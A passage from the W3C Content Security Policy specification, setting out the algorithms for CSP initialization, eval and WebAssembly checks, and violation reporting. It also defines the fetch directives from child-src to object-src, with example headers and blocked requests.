Given a global object global, the user agent performs the following steps in order to initialize CSP for global. This algorithm returns "`Allowed`" if global is allowed, and "`Blocked`" otherwise:

-
Let result be "`Allowed`".

-
For each policy of global’s CSP list’s policies:

-
For each directive of policy:

-
Execute directive’s initialization algorithm on global and policy. If its returned value is "`Blocked`", then set result to "`Blocked`".

-
Return result.


### 4.3. Integration with WebRTC

The administratively-prohibited algorithm calls § 4.3.1 Should RTC connections be blocked for global? when invoked, and prohibits all candidates if it returns "`Blocked`".


#### 4.3.1.  Should RTC connections be blocked for global?

Given a global object global, this algorithm returns "`Blocked`" if the active policy for global blocks RTC connections, and "`Allowed`" otherwise:

-
Let result be "`Allowed`".

-
For each policy of global’s CSP list’s policies:

-
For each directive of policy:

-
If directive’s webrtc pre-connect check returns "`Allowed`" when executed upon policy, continue.

-
Otherwise, let violation be the result of executing § 2.4.1 Create a violation object for global, policy, and directive on global, policy, and directive’s name.

-
Set violation’s resource to null.

-
Execute § 5.5 Report a violation on violation.

-
If policy’s disposition is "`enforce`", then set result to "`Blocked`".

-
Return result.


### 4.4. Integration with ECMAScript

ECMAScript defines a `HostEnsureCanCompileStrings()` abstract operation which allows the host environment to block the compilation of strings into ECMAScript code. This document defines an implementation of that abstract operation which examines the relevant CSP list to determine whether such compilation ought to be blocked.


#### 4.4.1.  EnsureCSPDoesNotBlockStringCompilation(realm, parameterStrings, bodyString, codeString, compilationType, parameterArgs, bodyArg)

Given a realm realm, a list of strings parameterStrings, a string bodyString, a string codeString, an enum (compilationType), a list of ECMAScript language values (parameterArgs), and an ECMAScript language value (bodyArg), this algorithm returns normally if string compilation is allowed, and throws an "`EvalError`" if not:

-
Let sourceString be codeString.

-
If compilationType is not "`TIMER`", then:

-
Let compilationSink be "Function" if compilationType is "`FUNCTION`", and "eval" otherwise.

-
Let isTrusted be `true` if bodyArg implements `TrustedScript`, and `false` otherwise.

-
If isTrusted is `true`, then:

-
Assert: bodyString is equal to bodyArg’s data.

-
Assert: parameterArgs’ size is equal to parameterStrings’ size.

-
For each index of the range 0 to parameterArgs’ size:

-
Let arg be parameterArgs[index].

-
If arg implements `TrustedScript`, then:

-
Assert: parameterStrings[index] is equal to arg’s data.

-
Otherwise, set isTrusted to `false`.

-
If isTrusted is `false`, then:

-
Set sourceString to the result of executing the get trusted type compliant string algorithm, with `TrustedScript`, realm, codeString, compilationSink, and `'script'`.

-
If the algorithm throws an error, throw an `EvalError`.

-
If sourceString is not equal to codeString, throw an `EvalError`.

-
Let result be "`Allowed`".

-
Let global be realm’s global object.

-
For each policy of global’s CSP list’s policies:

-
Let source-list be null.

-
If policy contains a directive whose name is "`script-src`", then set source-list to that directive’s value.

Otherwise if policy contains a directive whose name is "`default-src`", then set source-list to that directive’s value.

-
If source-list is not null:

-
Let trustedTypesRequired be the result of executing does sink type require trusted types?, with realm, `'script'`, and `false`.

-
If trustedTypesRequired is `true` and source-list contains a source expression which is an ASCII case-insensitive match for the string "`'trusted-types-eval'`", then skip the following steps.

-
If source-list contains a source expression which is an ASCII case-insensitive match for the string "`'unsafe-eval'`", then skip the following steps.

-
Let violation be the result of executing § 2.4.1 Create a violation object for global, policy, and directive on global, policy, and "`script-src`".

-
Set violation’s resource to "`eval`".

-
If source-list contains the expression "`'report-sample'`", then set violation’s sample to the substring of sourceString containing its first 40 characters.

-
Execute § 5.5 Report a violation on violation.

-
If policy’s disposition is "`enforce`", then set result to "`Blocked`".

-
If result is "`Blocked`", throw an `EvalError` exception.


### 4.5. Integration with WebAssembly

WebAssembly defines the `HostEnsureCanCompileWasmBytes()` abstract operation which allows the host environment to block the compilation of WebAssembly sources into executable code. This document defines an implementation of this abstract operation which examines the relevant CSP list to determine whether such compilation ought to be blocked.


#### 4.5.1.  EnsureCSPDoesNotBlockWasmByteCompilationrealm

Given a realm realm, this algorithm returns normally if compilation is allowed, and throws a `WebAssembly.CompileError` if not:

-
Let global be realm’s global object.

-
Let result be "`Allowed`".

-
For each policy of global’s CSP list’s policies:

-
Let source-list be null.

-
If policy contains a directive whose name is "`script-src`", then set source-list to that directive’s value.

Otherwise if policy contains a directive whose name is "`default-src`", then set source-list to that directive’s value.

-
If source-list is non-null, and does not contain a source expression which is an ASCII case-insensitive match for the string "`'unsafe-eval'`", and does not contain a source expression which is an ASCII case-insensitive match for the string "`'wasm-unsafe-eval'`", then:

-
Let violation be the result of executing § 2.4.1 Create a violation object for global, policy, and directive on global, policy, and "`script-src`".

-
Set violation’s resource to "`wasm-eval`".

-
Execute § 5.5 Report a violation on violation.

-
If policy’s disposition is "`enforce`", then set result to "`Blocked`".

-
If result is "`Blocked`", throw a `WebAssembly.CompileError` exception.


## 5.  Reporting

When one or more of a policy’s directives is violated, a csp violation report may be generated and sent out to a reporting endpoint associated with the policy.

csp violation reports have the report type "csp-violation".

csp violation reports are visible to `ReportingObserver`s.


```
dictionary CSPViolationReportBody : ReportBody {
  USVString documentURL;
  USVString? referrer;
  USVString? blockedURL;
  DOMString effectiveDirective;
  DOMString originalPolicy;
  USVString? sourceFile;
  DOMString? sample;
  SecurityPolicyViolationEventDisposition disposition;
  unsigned short statusCode;
  unsigned long? lineNumber;
  unsigned long? columnNumber;
};

```


When a directive that impacts script-like destinations has a `report-sha256`, `report-sha384` or `report-sha512` value, and a request with a script-like destination is fetched, a csp hash report will be generated and sent out to a reporting endpoint associated with the policy.

csp hash reports have the report type "csp-hash".

csp hash reports are not visible to `ReportingObserver`s.

A csp hash report body is a struct with the following fields: documentURL, subresourceURL, hash, destination, type.

  When a document’s response contains the headers:

```
Reporting-Endpoints: hashes-endpoint="https://example.com/reports"
Content-Security-Policy: script-src 'self' 'report-sha256'; report-to hashes-endpoint

```

 and the document loads the script "main.js", a report similar to the following one will be sent:

```
POST /reports HTTP/1.1
Host: example.com
...
Content-Type: application/reports+json

[{
  "type": "csp-hash",
  "age": 12,
  "url": "https://example.com/",
  "user_agent": "Mozilla/5.0 (X11; Linux i686; rv:132.0) Gecko/20100101 Firefox/132.0",
  "body": {
    "document_url": "https://example.com/",
    "subresource_url": "https://example.com/main.js",
    "hash": "sha256-85738f8f9a7f1b04b5329c590ebcb9e425925c6d0984089c43a022de4f19c281",
    "type": "subresource",
    "destination": "script"
  }
}]

```


### 5.1.  Violation DOM Events


```
enum SecurityPolicyViolationEventDisposition {
  "enforce", "report"
};

[Exposed=(Window,Worker)]
interface SecurityPolicyViolationEvent : Event {
    constructor(DOMString type, optional SecurityPolicyViolationEventInit eventInitDict = {});
    readonly    attribute USVString      documentURI;
    readonly    attribute USVString      referrer;
    readonly    attribute USVString      blockedURI;
    readonly    attribute DOMString      effectiveDirective;
    readonly    attribute DOMString      violatedDirective; // historical alias of effectiveDirective
    readonly    attribute DOMString      originalPolicy;
    readonly    attribute USVString      sourceFile;
    readonly    attribute DOMString      sample;
    readonly    attribute SecurityPolicyViolationEventDisposition      disposition;
    readonly    attribute unsigned short statusCode;
    readonly    attribute unsigned long  lineNumber;
    readonly    attribute unsigned long  columnNumber;
};

dictionary SecurityPolicyViolationEventInit : EventInit {
    USVString      documentURI = "";
    USVString      referrer = "";
    USVString      blockedURI = "";
    DOMString      violatedDirective = "";
    DOMString      effectiveDirective = "";
    DOMString      originalPolicy = "";
    USVString      sourceFile = "";
    DOMString      sample = "";
    SecurityPolicyViolationEventDisposition disposition = "enforce";
    unsigned short statusCode = 0;
    unsigned long  lineNumber = 0;
    unsigned long  columnNumber = 0;
};

```


### 5.2.  Obtain the `blockedURI` of a violation’s resource

Given a violation’s resource resource, this algorithm returns a string, to be used as the blocked URI field for violation reports.

-
Assert: resource is a URL or a string.

-
If resource is a URL, return the result of executing § 5.4 Strip URL for use in reports on resource.

-
Return resource.


### 5.3.  Obtain the deprecated serialization of violation

Given a violation violation, this algorithm returns a JSON text string representation of the violation, suitable for submission to a reporting endpoint associated with the deprecated `report-uri` directive.

-
Let body be a map with its keys initialized as follows:

"`document-uri`"

The result of executing § 5.4 Strip URL for use in reports on violation’s url.

"`referrer`"

The result of executing § 5.4 Strip URL for use in reports on violation’s referrer.

"`blocked-uri`"

The result of executing § 5.2 Obtain the blockedURI of a violation’s resource on violation’s resource.

"`effective-directive`"

violation’s effective directive

"`violated-directive`"

violation’s effective directive

"`original-policy`"

The serialization of violation’s policy

"`disposition`"

The disposition of violation’s policy

"`status-code`"

violation’s status

"`script-sample`"

violation’s sample

Note: The name `script-sample` was chosen for compatibility with an earlier iteration of this feature which has shipped in Firefox since its initial implementation of CSP. Despite the name, this field will contain samples for non-script violations, like stylesheets. The data contained in a `SecurityPolicyViolationEvent` object, and in reports generated via the new `report-to` directive, is named in a more encompassing fashion: `sample`.

-
If violation’s source file is not null:

-
Set body["`source-file`'] to the result of executing § 5.4 Strip URL for use in reports on violation’s source file.

-
Set body["`line-number`"] to violation’s line number.

-
Set body["`column-number`"] to violation’s column number.

-
Assert: If body["`blocked-uri`"] is not "`inline`", then body["`sample`"] is the empty string.

-
Return the result of serialize an infra value to JSON bytes given «[ "csp-report" → body ]».


### 5.4. Strip URL for use in reports
 Given a URL url, this algorithm returns a string representing the URL for use in violation reports:
-
If url’s scheme is not an HTTP(S) scheme, then return url’s scheme.

-
Set url’s fragment to the empty string.

-
Set url’s username to the empty string.

-
Set url’s password to the empty string.

-
Return the result of executing the URL serializer on url.


### 5.5.  Report a violation

Given a violation violation, this algorithm reports it to the endpoint specified in violation’s policy, and fires a `SecurityPolicyViolationEvent` at violation’s element, or at violation’s global object as described below:

-
Let global be violation’s global object.

-
Let target be violation’s element.

-
Queue a task to run the following steps:

Note: We "queue a task" here to ensure that the event targeting and dispatch happens after JavaScript completes execution of the task responsible for a given violation (which might manipulate the DOM).

-
If target is not null, and global is a `Window`, and target’s shadow-including root is not global’s associated `Document`, set target to null.

Note: This ensures that we fire events only at elements connected to violation’s policy’s `Document`. If a violation is caused by an element which isn’t connected to that document, we’ll fire the event at the document rather than the element in order to ensure that the violation is visible to the document’s listeners.

-
If target is null:

-
Set target to violation’s global object.

-
If target is a `Window`, set target to target’s associated `Document`.

-
If target implements `EventTarget`, fire an event named `securitypolicyviolation` that uses the `SecurityPolicyViolationEvent` interface at target with its attributes initialized as follows:

`documentURI`

The result of executing § 5.4 Strip URL for use in reports on violation’s url.

`referrer`

The result of executing § 5.4 Strip URL for use in reports on violation’s referrer.

`blockedURI`

The result of executing § 5.2 Obtain the blockedURI of a violation’s resource on violation’s resource.

`effectiveDirective`

violation’s effective directive

`violatedDirective`

violation’s effective directive

`originalPolicy`

The serialization of violation’s policy

`disposition`

violation’s disposition

`sourceFile`

The result of executing § 5.4 Strip URL for use in reports on violation’s source file, if violation’s source file is not null, or null otherwise.

`statusCode`

violation’s status

`lineNumber`

violation’s line number

`columnNumber`

violation’s column number

`sample`

violation’s sample

`bubbles`

`true`

`composed`

`true`

Note: We set the `composed` attribute, which means that this event can be captured on its way into, and will bubble its way out of a shadow tree. `target`, et al will be automagically scoped correctly for the main tree.

Note: Both `effectiveDirective` and `violatedDirective` are the same value. This is intentional to maintain backwards compatibility.

-
If violation’s policy’s directive set contains a directive named "`report-uri`" directive:

-
If violation’s policy’s directive set contains a directive named "`report-to`", skip the remaining substeps.

-
For each token of directive’s value:

-
Let endpoint be the result of executing the URL parser with token as the input, and violation’s url as the base URL.

-
If endpoint is not a valid URL, skip the remaining substeps.

-
Let request be a new request, initialized as follows:

method

"`POST`"

url

endpoint

origin

violation’s global object’s relevant settings object’s origin

traversable for user prompts

"`no-traversable`"

client

violation’s global object’s relevant settings object

destination

"`report`"

initiator

""

credentials mode

"`same-origin`"

keepalive

"`true`"

header list

A header list containing a single header whose name is "`Content-Type`", and value is "`application/csp-report`"

body

The result of executing § 5.3 Obtain the deprecated serialization of violation on violation

redirect mode

"`error`"

Note: request’s mode defaults to "`no-cors`"; the response is ignored entirely.

-
Fetch request. The result will be ignored.

Note: All of this should be considered deprecated. It sends a single request per violation, which simply isn’t scalable. As soon as this behavior can be removed from user agents, it will be.

Note: `report-uri` only takes effect if `report-to` is not present. That is, the latter overrides the former, allowing for backwards compatibility with browsers that don’t support the new mechanism.

-
If violation’s policy’s directive set contains a directive named "`report-to`" directive:

-
Let body be a new `CSPViolationReportBody`, initialized as follows:

`documentURL`

The result of executing § 5.4 Strip URL for use in reports on violation’s url.

`referrer`

The result of executing § 5.4 Strip URL for use in reports on violation’s referrer.

`blockedURL`

The result of executing § 5.2 Obtain the blockedURI of a violation’s resource on violation’s resource.

`effectiveDirective`

violation’s effective directive.

`originalPolicy`

The serialization of violation’s policy.

`sourceFile`

The result of executing § 5.4 Strip URL for use in reports on violation’s source file, if violation’s source file is not null, or null otherwise.

`sample`

violation’s sample.

`disposition`

violation’s disposition.

`statusCode`

violation’s status.

`lineNumber`

violation’s line number, if violation’s source file is not null, or null otherwise.

`columnNumber`

violation’s column number, if violation’s source file is not null, or null otherwise.

-
Let settings object be violation’s global object’s relevant settings object.

-
Generate and queue a report with the following arguments:

context

settings object

type

"csp-violation"

destination

directive’s value.

data

body


## 6.  Content Security Policy Directives

This specification defines a number of types of directives which allow developers to control certain aspects of their sites' behavior. This document defines directives which govern resource fetching (in § 6.1 Fetch Directives), directives which govern the state of a document (in § 6.3 Document Directives), directives which govern aspects of navigation (in § 6.4 Navigation Directives), and directives which govern reporting (in § 6.5 Reporting Directives). These form the core of Content Security Policy; other directives are defined in a modular fashion in ancillary documents (see § 6.6 Directives Defined in Other Documents for examples).

To mitigate the risk of cross-site scripting attacks, web developers SHOULD include directives that regulate sources of script and plugins. They can do so by including:

-
Both the script-src and object-src directives, or

-
a default-src directive

In either case, developers SHOULD NOT include either `'unsafe-inline'`, or `data:` as valid sources in their policies. Both enable XSS attacks by allowing code to be included directly in the document itself; they are best avoided completely.


### 6.1.  Fetch Directives

Fetch directives control the locations from which certain resource types may be loaded. For instance, script-src allows developers to allow trusted sources of script to execute on a page, while font-src controls the sources of web fonts.


#### 6.1.1. `child-src`

The `child-src` directive governs the creation of child navigables (e.g. `iframe` and `frame` navigations) and Worker execution contexts. The syntax for the directive’s name and value is described by the following ABNF:


```
directive-name  = "child-src"
directive-value = serialized-source-list

```


This directive controls requests which will populate a frame or a worker. More formally, requests falling into one of the following categories:

-
destination is "`frame`", "`iframe`", "`object`", or "`embed`".

-
destination is either "`serviceworker`", "`sharedworker`", or "`worker`" (which are fed to the run a worker algorithm for `ServiceWorker`, `SharedWorker`, and `Worker`, respectively).

  Given a page with the following Content Security Policy:

```
Content-Security-Policy: child-src https://example.com/

```


Fetches for the following code will all return network errors, as the URLs provided do not match `child-src`’s source list:


```
<iframe src="https://example.org"></iframe>
<script>
  var blockedWorker = new Worker("data:application/javascript,...");
</script>

```


6.1.1.1.  `child-src` Pre-request check
This directive’s pre-request check is as follows:

Given a request request, a policy policy, and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `child-src` and policy is "`No`", return "`Allowed`".

-
Return the result of executing the pre-request check for the directive whose name is name on request, policy, and self-origin using this directive’s value for the comparison.

6.1.1.2.  `child-src` Post-request check
This directive’s post-request check is as follows:

Given a request request, a response response, a policy policy and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `child-src` and policy is "`No`", return "`Allowed`".

-
Return the result of executing the post-request check for the directive whose name is name on request, response, policy, and self-origin, using this directive’s value for the comparison.


#### 6.1.2. `connect-src`

The connect-src directive restricts the URLs which can be loaded using script interfaces. The syntax for the directive’s name and value is described by the following ABNF:


```
directive-name  = "connect-src"
directive-value = serialized-source-list

```


This directive controls requests which transmit or receive data from other origins. This includes APIs like `fetch()`, [XHR], [EVENTSOURCE], [BEACON], and `a`’s `ping`. This directive also controls WebSocket [WEBSOCKETS] connections, though those aren’t technically part of Fetch.

  JavaScript offers a few mechanisms that directly connect to an external server to send or receive information. `EventSource` maintains an open HTTP connection to a server in order to receive push notifications, `WebSockets` open a bidirectional communication channel between your browser and a server, and `XMLHttpRequest` makes arbitrary HTTP requests on your behalf. These are powerful APIs that enable useful functionality, but also provide tempting avenues for data exfiltration.
The `connect-src` directive allows you to ensure that these and similar sorts of connections are only opened to origins you trust. Sending a policy that defines a list of source expressions for this directive is straightforward. For example, to limit connections to only `https://example.com`, send the following header:


```
Content-Security-Policy: connect-src https://example.com/

```


Fetches for the following code will all return network errors, as the URLs provided do not match `connect-src`’s source list:


```
<a href="/" ping="https://example.org">Follow link</a>
<script>
  var xhr = new XMLHttpRequest();
  xhr.open('GET', 'https://example.org/');
  xhr.send();

  var ws = new WebSocket("wss://example.org/");

  var es = new EventSource("https://example.org/");

  navigator.sendBeacon("https://example.org/", "example data");
</script>

```


6.1.2.1.  `connect-src` Pre-request check
This directive’s pre-request check is as follows:

Given a request request, a policy policy, and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `connect-src` and policy is "`No`", return "`Allowed`".

-
Let source list be directive’s value.

-
If request’s mode is "`webtransport`" and request’s WebTransport-hash list is not empty:

-
If source list contains a source expression which is an ASCII case-insensitive match for the `keyword-source` "`'unsafe-webtransport-hashes'`", return "`Allowed`".

-
Return "`Blocked`".

-
If the result of executing § 6.7.2.5 Does request match source list? on request, source list, and self-origin, is "`Matches`", return "`Allowed`".

-
Return "`Blocked`".

6.1.2.2.  `connect-src` Post-request check
This directive’s post-request check is as follows:

Given a request request, a response response, a policy policy and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `connect-src` and policy is "`No`", return "`Allowed`".

-
Let source list be directive’s value.

-
If request’s mode is "`webtransport`" and request’s WebTransport-hash list is not empty:

-
If source list contains a source expression which is an ASCII case-insensitive match for the `keyword-source` "`'unsafe-webtransport-hashes'`", return "`Allowed`".

-
Return "`Blocked`".

-
If the result of executing § 6.7.2.6 Does response to request match source list? on response, request, source list, and self-origin, is "`Matches`", return "`Allowed`".

-
Return "`Blocked`".


#### 6.1.3. `default-src`

The default-src directive serves as a fallback for the other fetch directives. The syntax for the directive’s name and value is described by the following ABNF:


```
directive-name  = "default-src"
directive-value = serialized-source-list

```


If a default-src directive is present in a policy, its value will be used as the policy’s default source list. That is, given `default-src 'none'; script-src 'self'`, script requests will use `'self'` as the source list to match against. Other requests will use `'none'`. This is spelled out in more detail in the § 4.1.2 Should request be blocked by Content Security Policy? and § 4.1.3 Should response to request be blocked by Content Security Policy? algorithms.

 Resource hints such as `prefetch` and `preconnect` generate requests that aren’t tied to any specific fetch directive, but are instead governed by the union of servers allowed in all of a policy’s directives' source lists. If default-src is not specified, these requests will always be allowed. For more information, see § 8.6 Exfiltration. [HTML]
  The following header:

```
Content-Security-Policy: default-src 'self'

```


will have the same behavior as the following header:


```
Content-Security-Policy: connect-src 'self';
                         font-src 'self';
                         frame-src 'self';
                         img-src 'self';
                         manifest-src 'self';
                         media-src 'self';
                         object-src 'self';
                         script-src-elem 'self';
                         script-src-attr 'self';
                         style-src-elem 'self';
                         style-src-attr 'self';
                         worker-src 'self'

```


That is, when `default-src` is set, every fetch directive that isn’t explicitly set will fall back to the value `default-src` specifies.

  There is no inheritance. If a `script-src` directive is explicitly specified, for example, then the value of `default-src` has no influence on script requests. That is, the following header:

```
Content-Security-Policy: default-src 'self'; script-src-elem https://example.com

```


will have the same behavior as the following header:


```
Content-Security-Policy: connect-src 'self';
                         font-src 'self';
                         frame-src 'self';
                         img-src 'self';
                         manifest-src 'self';
                         media-src 'self';
                         object-src 'self';
                         script-src-elem https://example.com;
                         script-src-attr 'self';
                         style-src-elem 'self';
                         style-src-attr 'self';
                         worker-src 'self'

```


Given this behavior, one good way to build a policy for a site would be to begin with a `default-src` of `'none'`, and to build up a policy from there which allowed only those resource types which are necessary for the particular page the policy will apply to.

6.1.3.1.  `default-src` Pre-request check
This directive’s pre-request check is as follows:

Given a request request, a policy policy, and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `default-src` and policy is "`No`", return "`Allowed`".

-
Return the result of executing the pre-request check for the directive whose name is name on request, policy, and self-origin, using this directive’s value for the comparison.

6.1.3.2.  `default-src` Post-request check
This directive’s post-request check is as follows:

Given a request request, a response response, a policy policy and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `default-src` and policy is "`No`", return "`Allowed`".

-
Return the result of executing the post-request check for the directive whose name is name on request, response, policy, and self-origin, using this directive’s value for the comparison.

6.1.3.3.  `default-src` Inline Check
This directive’s inline check algorithm is as follows:

Given an `Element` element, a string type, a policy policy and a string source:

-
Let name be the result of executing § 6.8.2 Get the effective directive for inline checks on type.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `default-src` and policy is "`No`", return "`Allowed`".

-
Otherwise, return the result of executing the inline check for the directive whose name is name on element, type, policy and source, using this directive’s value for the comparison.


#### 6.1.4. `font-src`

The font-src directive restricts the URLs from which font resources may be loaded. The syntax for the directive’s name and value is described by the following ABNF:


```
directive-name  = "font-src"
directive-value = serialized-source-list

```


  Given a page with the following Content Security Policy:

```
Content-Security-Policy: font-src https://example.com/

```


Fetches for the following code will return a network error, as the URL provided does not match `font-src`’s source list:


```
<style>
  @font-face {
    font-family: "Example Font";
    src: url("https://example.org/font");
  }
  body {
    font-family: "Example Font";
  }
</style>

```


6.1.4.1.  `font-src` Pre-request check
This directive’s pre-request check is as follows:

Given a request request, a policy policy, and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `font-src` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.2.5 Does request match source list? on request, this directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".

6.1.4.2.  `font-src` Post-request check
This directive’s post-request check is as follows:

Given a request request, a response response, a policy policy and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `font-src` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.2.6 Does response to request match source list? on response, request, this directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".


#### 6.1.5. `frame-src`

The frame-src directive restricts the URLs which may be loaded into child navigables. The syntax for the directive’s name and value is described by the following ABNF:


```
directive-name  = "frame-src"
directive-value = serialized-source-list

```


  Given a page with the following Content Security Policy:

```
Content-Security-Policy: frame-src https://example.com/

```


Fetches for the following code will return a network errors, as the URL provided do not match `frame-src`’s source list:


```
<iframe src="https://example.org/">
</iframe>

```


6.1.5.1.  `frame-src` Pre-request check
This directive’s pre-request check is as follows:

Given a request request, a policy policy, and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `frame-src` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.2.5 Does request match source list? on request, this directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".

6.1.5.2.  `frame-src` Post-request check
This directive’s post-request check is as follows:

Given a request request, a response response, a policy policy and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `frame-src` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.2.6 Does response to request match source list? on response, request, this directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".


#### 6.1.6. `img-src`

The img-src directive restricts the URLs from which image resources may be loaded. The syntax for the directive’s name and value is described by the following ABNF:


```
directive-name  = "img-src"
directive-value = serialized-source-list

```


This directive controls requests which load images. More formally, this includes requests whose destination is "`image`" [FETCH].

  Given a page with the following Content Security Policy:

```
Content-Security-Policy: img-src https://example.com/

```


Fetches for the following code will return a network errors, as the URL provided do not match `img-src`’s source list:


```
<img src="https://example.org/img">

```


6.1.6.1.  `img-src` Pre-request check
This directive’s pre-request check is as follows:

Given a request request, a policy policy, and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `img-src` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.2.5 Does request match source list? on request, this directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".

6.1.6.2.  `img-src` Post-request check
This directive’s post-request check is as follows:

Given a request request, a response response, a policy policy and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `img-src` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.2.6 Does response to request match source list? on response, request, this directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".


#### 6.1.7. `manifest-src`

The manifest-src directive restricts the URLs from which application manifests may be loaded [APPMANIFEST]. The syntax for the directive’s name and value is described by the following ABNF:


```
directive-name  = "manifest-src"
directive-value = serialized-source-list

```


  Given a page with the following Content Security Policy:

```
Content-Security-Policy: manifest-src https://example.com/

```


Fetches for the following code will return a network errors, as the URL provided do not match `manifest-src`’s source list:


```
<link rel="manifest" href="https://example.org/manifest">

```


6.1.7.1.  `manifest-src` Pre-request check
This directive’s pre-request check is as follows:

Given a request request, a policy policy, and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `manifest-src` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.2.5 Does request match source list? on request, this directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".

6.1.7.2.  `manifest-src` Post-request check
This directive’s post-request check is as follows:

Given a request request, a response response, a policy policy and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `manifest-src` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.2.6 Does response to request match source list? on response, request, this directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".


#### 6.1.8. `media-src`

The media-src directive restricts the URLs from which video, audio, and associated text track resources may be loaded. The syntax for the directive’s name and value is described by the following ABNF:


```
directive-name  = "media-src"
directive-value = serialized-source-list

```


  Given a page with the following Content Security Policy:

```
Content-Security-Policy: media-src https://example.com/

```


Fetches for the following code will return a network errors, as the URL provided do not match `media-src`’s source list:


```
<audio src="https://example.org/audio"></audio>
<video src="https://example.org/video">
    <track kind="subtitles" src="https://example.org/subtitles">
</video>

```


6.1.8.1.  `media-src` Pre-request check
This directive’s pre-request check is as follows:

Given a request request, a policy policy, and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `media-src` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.2.5 Does request match source list? on request, this directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".

6.1.8.2.  `media-src` Post-request check
This directive’s post-request check is as follows:

Given a request request, a response response, a policy policy and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `media-src` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.2.6 Does response to request match source list? on response, request, this directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".


#### 6.1.9. `object-src`

The object-src directive restricts the URLs from which plugin content may be loaded. The syntax for the directive’s name and value is described by the following ABNF:


```
directive-name  = "object-src"
directive-value = serialized-source-list

```


  Given a page with the following Content Security Policy:

```
Content-Security-Policy: object-src https://example.com/

```


Fetches for the following code will return a network errors, as the URL provided do not match `object-src`’s source list:


```
<embed src="https://example.org/flash"></embed>
<object data="https://example.org/flash"></object>

```


If plugin content is loaded without an associated URL (perhaps an `object` element lacks a `data` attribute, but loads some default plugin based on the specified `type`), it MUST be blocked if `object-src`’s value is `'none'`, but will otherwise be allowed.

Note: The `object-src` directive acts upon any request made on behalf of an `object` or `embed` element. This includes requests which would populate the child navigable generated by the former two (also including navigations). This is true even when the data is semantically equivalent to content which would otherwise be restricted by another directive, such as an `object` element with a `text/html` MIME type.

Note: When a plugin resource is navigated to directly (that is, as a plugin inside a navigable, and not as an embedded subresource via `embed` or `object`), any policy delivered along with that resource will be applied to the resulting `Document`. This means, for instance, that developers can prevent the execution of arbitrary resources as plugin content by delivering the policy `object-src 'none'` along with a response. Given plugins' power (and the sometimes-interesting security model presented by Flash and others), this could mitigate the risk of attack vectors like Rosetta Flash.

6.1.9.1.  `object-src` Pre-request check
This directive’s pre-request check is as follows:

Given a request request, a policy policy, and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `object-src` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.2.5 Does request match source list? on request, this directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".

6.1.9.2.  `object-src` Post-request check
This directive’s post-request check is as follows:

Given a request request, a response response, a policy policy and an origin self-origin:

-
Let name be the result of executing § 6.8.1 Get the effective directive for request on request.

-
If the result of executing § 6.8.4 Should fetch directive execute on name, `object-src` and policy is "`No`", return "`Allowed`".

-
If the result of executing § 6.7.2.6 Does response to request match source list? on response, request, this directive’s value, and self-origin, is "`Does Not Match`", return "`Blocked`".

-
Return "`Allowed`".


